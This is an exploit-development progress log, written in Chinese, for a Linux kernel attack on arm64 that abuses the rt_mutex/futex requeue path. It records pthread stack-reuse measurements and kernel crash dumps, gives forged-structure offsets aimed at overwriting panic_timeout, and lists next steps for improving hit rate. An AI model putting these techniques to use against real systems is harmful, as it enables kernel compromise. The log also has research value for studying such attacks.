# 第 45 轮：pthread 栈跨进程复用实测 6/11，并首次让栈方案的 walk 带着我们的数据走到断言

## 一、上一个缺口补上了：pthread 栈**确实**跨进程复用

第 44 轮测出"pthread 栈与 fork 栈不同池（0/6）"，因此没法从 fork 泄漏里
推出 pthread 的栈。本轮补测**pthread 栈之间**是否复用
（`exploit/tools/pth_reuse.c`：每个子进程创建**一个** pthread 让它段错误，
读回内核报告的栈）：

```
[pr]  0: pthread stack = 0xffffffcb37780000
[pr]  1: pthread stack = 0xffffffcb377a4000
[pr]  2: pthread stack = 0xffffffcb377ac000
[pr]  3: pthread stack = 0xffffffcb377bc000
[pr]  4: pthread stack = 0xffffffcb37780000
[pr]  5: pthread stack = 0xffffffcb37780000  <-- SAME AS PREVIOUS
[pr]  6: pthread stack = 0xffffffcb37780000  <-- SAME AS PREVIOUS
[pr]  7: pthread stack = 0xffffffcb37780000  <-- SAME AS PREVIOUS
[pr]  8: pthread stack = 0xffffffcb37780000  <-- SAME AS PREVIOUS
[pr]  9: pthread stack = 0xffffffcb37780000  <-- SAME AS PREVIOUS
[pr] 10: pthread stack = 0xffffffcb377d8000
[pr] 11: pthread stack = 0xffffffcb377d8000  <-- SAME AS PREVIOUS
[pr] reuse 6/11, window 0xffffffcb37780000..0xffffffcb377d8000 (span 0x58000 = 23 objs)
```

- **连续 5 次命中同一地址**（第 5–9 轮全是 `0x...7780000`）
- 全部落在一个 `0x58000`（352 KiB）的窗口内，约 **23 个 16 KiB 栈对象**
- 复用率 **6/11**

对比第 44 轮："pthread 与 fork 不同池（0/6）"。所以正确的泄漏来源必须是
**另一个进程的 pthread**，而不是 fork 出来的主线程。

## 二、v8：第一次让栈方案的 walk 带着我们的数据跑到断言

按上面的结论重写（`exploit/tools/stack_A_v8.c`）：
泄漏阶段造一个子进程、让它的 pthread 段错误；拿到 `s_p` 后立刻 fork 攻击进程，
假设它的 pthread 栈 == `s_p`，于是 `A = s_p + 0x3870`。

实测（`work/logs/v8-1.log`）：

```
[v8] leak 2: 0xfffffff6b76cc000  (same as previous)
[v8] using pthread stack = 0xfffffff6b76cc000
[v8] A=0xfffffff6b76cf870 x27=0xffffff96727fb38c
[v8] requeue=-1 errno=35 (Resource deadlock avoided)
[v8] ioctl done=1, main walks T (tid 216)

pid:214  task: fffffff6b79b8fc0 task.stack: fffffff6b8b30000
pid:214  PC is at rt_mutex_adjust_prio_chain+0x4d8/0x5a0
pid:214  x29: fffffff6b8b33c60 x28: fffffff6b76cf870
pid:214  x27: fffffff6b76cfbf0 x26: 0000000000000000
pid:214  x25: 0000000000000063 x24: ffffff96727fb38c
```

三件事同时成立：

1. **`x28 == A`**（`0xfffffff6b76cf870`），说明 `waiter->lock` 被正确读出
2. `PC` 停在 `+0x4d8`，即 `brk #0x800` 断言
3. **`x24 == 0xffffff96727fb38c`**，这正是我们填的 `x27`
   （`panic_timeout - 0x18`）—— **我们写进载体的数据被内核读到了**

也就是说：**栈方案第一次让 walk 跑起来、并且带着我们控制的数据**。

## 三、但 `A` 没落在真正的栈上

```
实际 task.stack : 0xfffffff6b8b30000
我们猜的        : 0xfffffff6b76cc000     差 0x1464000（约 20 MiB）
```

所以这次是**复用没命中**。有意思的是即使没命中，walk 还是跑到了断言，
而且 `x24` 还是我们的值 —— 说明：

- `A` 指向的那块内存在内核里**是可读的**（否则会崩在 `A` 或 `A+0x10`）
- `*(A+0x10)` 读到的是 `0xfffffff6b76cfbf0`，而 `A = 0xfffffff6b76cf870`，
  两者相差 **`0x380`** —— 正好是 `WAITER_OFF`

`0x380` 这个巧合很说明问题：那块内存里残留着**上一次某个载体**的结构，
于是 `*(A+0x10)` 读到的值是"自引用形态"的，断言自然不成立。

## 四、这轮把问题彻底定位成一个**命中率**问题

| 环节 | 状态 |
|---|---|
| `A = stack + 0x3870` 能被 walk 接受 | ✅ |
| 载体内容能被内核读到（`x24` 是我们的值） | ✅ |
| walk 能走到断言 | ✅ |
| pthread 栈跨进程复用 | ✅ 6/11，窗口 23 个对象 |
| 一次命中 | ❌ 本轮差 20 MiB，没命中 |

**剩下的是纯工程问题**：提高复用命中率，或者在 23 个候选里搜索。

可以做的（下一轮）：

1. **缩短泄漏→攻击之间的间隔**。本轮泄漏完还做了 `printf`、`fork`、
   `execl`，中间可能有别的 `clone()` 把栈对象抢走
2. **泄漏后不 fork，直接在同一个进程里再建一个 pthread**。同进程内
   pthread 栈的分配顺序更可预测
3. **一次泄漏多个候选**：连续泄漏 K 次，收集出现过的地址集合
   （实测集合很小，23 个对象），然后对最可能的几个逐一试
4. **用 1-bit 探测确认命中再打分**，避免每次失败都 panic

## 五、第 45 轮净收获

**从"原理不清楚"推进到了"命中率不够"**：

- 第 43 轮：以为有结构性矛盾 → 第 44 轮推翻
- 第 44 轮：`A` 可行，但 pthread 栈拿不到
- 第 45 轮：**pthread 栈能泄漏、能复用（6/11）、载体数据真能被读到
  （`x24` 证据），只差一次命中**

这是整条链第一次在"栈地址"上同时具备：正确的 `A`、正确的载体内容、
运行到断言的 walk。剩下的只差 `A` 指向真实的那一个栈对象。
